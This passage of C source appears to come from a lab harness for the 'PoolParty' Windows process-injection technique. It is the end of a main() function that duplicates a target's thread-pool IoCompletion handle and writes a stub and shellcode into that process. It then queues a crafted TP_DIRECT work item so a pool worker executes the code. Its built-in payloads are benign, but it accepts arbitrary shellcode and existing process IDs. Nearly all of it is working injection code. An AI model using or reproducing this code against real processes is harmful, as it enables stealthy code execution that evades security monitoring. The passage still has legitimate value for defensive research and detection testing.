            forced_iocp_handle = (HANDLE)(ULONG_PTR)strtoull(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    load_dynamic_apis();

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 10: PoolParty (thread-pool TP_DIRECT work-item injection)\n");
    printf("[*] required precondition: target has an active worker factory/thread pool "
           "with a waiting worker and a duplicable IoCompletion handle; no "
           "CreateRemoteThread or APC\n");

    if (strcmp(variant_name, "direct") != 0 && strcmp(variant_name, "7") != 0) {
        fprintf(stderr, "[-] unsupported PoolParty variant '%s' (this build implements "
                        "variant 7: TP_DIRECT insertion via --variant direct)\n",
                variant_name);
        return 2;
    }
    if (!g_pNtQueryInformationProcess || !g_pNtQueryObject ||
        !g_pNtSetIoCompletion) {
        fprintf(stderr, "[-] required ntdll APIs are unavailable "
                        "(NtQueryInformationProcess/NtQueryObject/NtSetIoCompletion)\n");
        return 1;
    }

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, "
                            "create_temp_file, exit_error)\n", payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    if (target_pid != 0 && result_check && strcmp(result_check, "exit_error") == 0) {
        fprintf(stderr, "[-] refusing to inject exit_error into existing --pid %lu; "
                        "exit_error is only allowed on a self-spawned victim\n",
                (unsigned long)target_pid);
        if (sc_owned) {
            free((void *)sc);
        }
        return 2;
    }

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        printf("[*] lab victim precondition: --victim-mode pool creates an active "
               "thread pool with one worker, periodic timer and pending wait "
               "(test harness only, not a generic real target)\n");
        Sleep(250); /* let the victim create its thread pool and worker */
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; target must already have an active "
               "thread pool/worker factory and duplicable IoCompletion handle "
               "(use --iocp-handle HANDLE to select one explicitly)\n",
               (unsigned long)target_pid);
        printf("[*] required access: PROCESS_VM_OPERATION|PROCESS_VM_WRITE|"
               "PROCESS_VM_READ|PROCESS_DUP_HANDLE|PROCESS_QUERY_INFORMATION|"
               "SYNCHRONIZE\n");
    }

    /* 1. Open target process (no PROCESS_CREATE_THREAD). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_DUP_HANDLE |
                         PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu; needs "
                        "PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|"
                        "PROCESS_DUP_HANDLE|PROCESS_QUERY_INFORMATION)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* 2. Enumerate target handles and duplicate worker factory / IoCompletion. */
    if (!query_handle_snapshot(h_proc, &snap)) {
        fprintf(stderr, "[-] NtQueryInformationProcess(ProcessHandleInformation) "
                        "failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] target handle snapshot: %lu handle(s)\n",
           (unsigned long)snap->NumberOfHandles);

    h_worker_factory = find_target_handle_by_type(
        h_proc, snap, L"TpWorkerFactory", NULL,
        WORKER_FACTORY_ALL_ACCESS | WORKER_FACTORY_QUERY_INFORMATION |
        WORKER_FACTORY_SET_INFORMATION,
        &matched_worker_factory, NULL);
    if (forced_iocp_handle != NULL) {
        h_iocp = find_target_handle_in_snapshot(h_proc, snap, forced_iocp_handle,
                                                L"IoCompletion",
                                                IO_COMPLETION_ALL_ACCESS,
                                                &iocp_granted);
        if (h_iocp) {
            matched_iocp = forced_iocp_handle;
        } else {
            fprintf(stderr, "[-] --iocp-handle 0x%p was not found as a live "
                            "IoCompletion handle in target pid %lu\n",
                    forced_iocp_handle, (unsigned long)target_pid);
        }
    }
    if (h_worker_factory) {
        printf("[+] duplicated TpWorkerFactory handle: target=0x%p local=0x%p\n",
               matched_worker_factory, h_worker_factory);
        if (!h_iocp) {
            h_iocp = probe_worker_factory_completion_port(h_proc, h_worker_factory,
                                                          snap, &matched_iocp);
        }
    } else {
        printf("[*] no duplicable TpWorkerFactory handle found; scanning for "
               "IoCompletion handle only\n");
    }

    if (!h_iocp) {
        h_iocp = find_target_handle_by_type(h_proc, snap, L"IoCompletion", NULL,
                                            IO_COMPLETION_ALL_ACCESS,
                                            &matched_iocp, &iocp_granted);
    }
    if (!h_iocp) {
        fprintf(stderr, "[-] precondition not met: no duplicable IoCompletion handle "
                        "found in target pid %lu (target may not have an active "
                        "thread pool/worker factory, or access is insufficient)\n",
                (unsigned long)target_pid);
        goto cleanup;
    }
    if (h_iocp && iocp_granted == 0) {
        /* find_target_handle_in_snapshot / probe path may not set granted */
        iocp_granted = IO_COMPLETION_ALL_ACCESS;
    }
    printf("[+] duplicated IoCompletion handle: target=0x%p local=0x%p "
           "granted=0x%lx\n", matched_iocp, h_iocp, (unsigned long)iocp_granted);
    if ((iocp_granted & IO_COMPLETION_MODIFY_STATE) == 0) {
        fprintf(stderr, "[-] duplicated IoCompletion handle lacks "
                        "IO_COMPLETION_MODIFY_STATE (0x%lx)\n",
                (unsigned long)iocp_granted);
        goto cleanup;
    }

    /* 3. Allocate and stage executable stub + shellcode (RW -> RX). */
    {
        SIZE_T shell_off = 0x40;
        SIZE_T need = shell_off + align_up_u64((ULONGLONG)sc_size, 16);
        exec_buf_size = (SIZE_T)align_up_u64((ULONGLONG)need, 0x1000);
        exec_buf = VirtualAllocEx(h_proc, NULL, exec_buf_size,
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!exec_buf) {
            fprintf(stderr, "[-] VirtualAllocEx(exec staging %lu bytes) failed "
                            "(error %lu)\n", (unsigned long)exec_buf_size,
                    GetLastError());
            goto cleanup;
        }
        direct_buf = VirtualAllocEx(h_proc, NULL, direct_buf_size,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!direct_buf) {
            fprintf(stderr, "[-] VirtualAllocEx(TP_DIRECT %lu bytes) failed "
                            "(error %lu)\n", (unsigned long)direct_buf_size,
                    GetLastError());
            goto cleanup;
        }
        stub_addr = exec_buf;
        shell_addr = (BYTE *)exec_buf + shell_off;
        marker_addr = (BYTE *)direct_buf + MARKER_OFFSET;

        stub_len = build_callback_stub(stub, (ULONGLONG)(ULONG_PTR)shell_addr,
                                       (ULONGLONG)(ULONG_PTR)marker_addr);
        staged_size = align_up_u64((ULONGLONG)shell_off, 16) +
                      align_up_u64((ULONGLONG)sc_size, 16);
        staged = (BYTE *)calloc(1, staged_size);
        if (!staged) {
            fprintf(stderr, "[-] out of memory building staged stub/shellcode\n");
            goto cleanup;
        }
        memcpy(staged, stub, stub_len);
        memcpy(staged + shell_off, sc, sc_size);

        if (!WriteProcessMemory(h_proc, exec_buf, staged, staged_size, &written) ||
            written != staged_size) {
            fprintf(stderr, "[-] WriteProcessMemory(stub+shellcode) failed "
                            "(error %lu, %lu/%lu)\n", GetLastError(),
                    (unsigned long)written, (unsigned long)staged_size);
            goto cleanup;
        }
        ZeroMemory(&direct, sizeof(direct));
        direct.Callback = stub_addr;
        {
            BYTE *direct_page = (BYTE *)calloc(1, direct_buf_size);
            if (!direct_page) {
                fprintf(stderr, "[-] out of memory building TP_DIRECT page\n");
                goto cleanup;
            }
            memcpy(direct_page, &direct, sizeof(direct));
            if (!WriteProcessMemory(h_proc, direct_buf, direct_page,
                                    direct_buf_size, &written) ||
                written != direct_buf_size) {
                free(direct_page);
                fprintf(stderr, "[-] WriteProcessMemory(TP_DIRECT) failed "
                                "(error %lu, %lu/%lu)\n", GetLastError(),
                        (unsigned long)written, (unsigned long)direct_buf_size);
                goto cleanup;
            }
            free(direct_page);
        }
        {
            DWORD old_prot = 0;
            if (!VirtualProtectEx(h_proc, exec_buf, exec_buf_size,
                                  PAGE_EXECUTE_READ, &old_prot)) {
                fprintf(stderr, "[-] VirtualProtectEx(stub+shellcode RW->RX) "
                                "failed (error %lu)\n", GetLastError());
                goto cleanup;
            }
        }
        printf("[+] staged callback stub at 0x%p (%lu bytes), shellcode at 0x%p "
               "(%lu bytes), exec page RX\n",
               stub_addr, (unsigned long)stub_len, shell_addr,
               (unsigned long)sc_size);
        printf("[+] remote TP_DIRECT at 0x%p (size=%lu, callback=0x%p), "
               "completion marker=0x%p\n",
               direct_buf, (unsigned long)sizeof(TP_DIRECT_LOCAL),
               direct.Callback, marker_addr);
    }

    /* 4. Queue the crafted TP_DIRECT work item to the target's IoCompletion. */
    {
        NTSTATUS status = g_pNtSetIoCompletion(h_iocp, direct_buf, NULL, 0, 0);
        if (!NT_SUCCESS(status)) {
            fprintf(stderr, "[-] NtSetIoCompletion(0x%p, key=0x%p) failed "
                            "(status 0x%08lx)\n",
                    h_iocp, direct_buf, (unsigned long)status);
            goto cleanup;
        }
        packet_queued = 1;
        printf("[+] NtSetIoCompletion: queued TP_DIRECT packet key=0x%p to target "
               "worker factory IoCompletion\n", direct_buf);
        printf("[*] waiting up to %lu ms for a target thread-pool worker to "
               "dequeue the packet and call the stub\n",
               (unsigned long)timeout_ms);
    }

    /* 5. Wait for execution / completion marker / process exit. */
    if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr, "[-] target did not execute exit_error payload within "
                            "%lu ms (no waiting thread-pool worker dequeued the "
                            "TP_DIRECT packet)\n", (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n",
               (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode executed from a "
               "thread-pool worker with exit code 42\n");
        marker_seen = 1; /* completion established via process exit */
    } else {
        int exited = 0;
        DWORD exit_code = 0;
        if (!wait_for_marker_or_exit(h_proc, marker_addr, timeout_ms,
                                     &exited, &exit_code)) {
            if (exited) {
                process_exited = 1;
                process_code = exit_code;
                fprintf(stderr, "[-] target process exited before completion marker "
                                "(exit code %lu)\n", (unsigned long)process_code);
            } else {
                fprintf(stderr, "[-] no thread-pool worker executed the TP_DIRECT "
                                "callback within %lu ms (target may lack an active "
                                "worker factory/waiting worker or a usable "
                                "IoCompletion handle)\n", (unsigned long)timeout_ms);
            }
            goto cleanup;
        }
        marker_seen = 1;
        printf("[+] thread-pool worker ran callback stub: payload returned and "
               "wrote completion marker 0x%08lx\n", (unsigned long)COMPLETION_MARKER);

        /* Let the stub return to the pool dispatcher before freeing buffers. */
        Sleep(SETTLE_MS);
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            fprintf(stderr, "[-] target process exited after payload execution "
                            "(exit code %lu)\n", (unsigned long)process_code);
            goto cleanup;
        }

        /* 6. Verify embedded payload side effect. */
        if (result_check && strcmp(result_check, "create_temp_file") == 0) {
            WCHAR path[MAX_PATH + 64];
            char path_ascii[MAX_PATH + 128];
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid) &&
                GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                WideCharToMultiByte(CP_ACP, 0, path, -1, path_ascii,
                                    sizeof(path_ascii), NULL, NULL);
                printf("[+] verified temp file created: %s\n", path_ascii);
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        } else if (result_check && strcmp(result_check, "print_message") == 0) {
            printf("[+] verified payload execution; print_message output should appear "
                   "on target stdout (MutaGen-ICE)\n");
        }
        printf("[+] target process still running after pool callback\n");
    }

    rc = 0;

cleanup:
    /* Free staged buffers only when it is safe: either the packet was never
     * queued, the process exited, or the callback completed and settled. */
    if (h_proc && !process_exited) {
        if (!packet_queued || marker_seen) {
            if (exec_buf) {
                VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE);
                exec_buf = NULL;
            }
            if (direct_buf) {
                VirtualFreeEx(h_proc, direct_buf, 0, MEM_RELEASE);
                direct_buf = NULL;
            }
        } else {
            fprintf(stderr, "[*] TP_DIRECT packet was queued but no completion was "
                            "observed; leaving staged buffers at 0x%p/0x%p allocated "
                            "because a pool worker may still reference them\n",
                    exec_buf, direct_buf);
        }
    }

    if (staged) free(staged);
    if (snap) free(snap);
    if (h_iocp) CloseHandle(h_iocp);
    if (h_worker_factory) CloseHandle(h_worker_factory);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned) {
        if (pi.hThread) CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
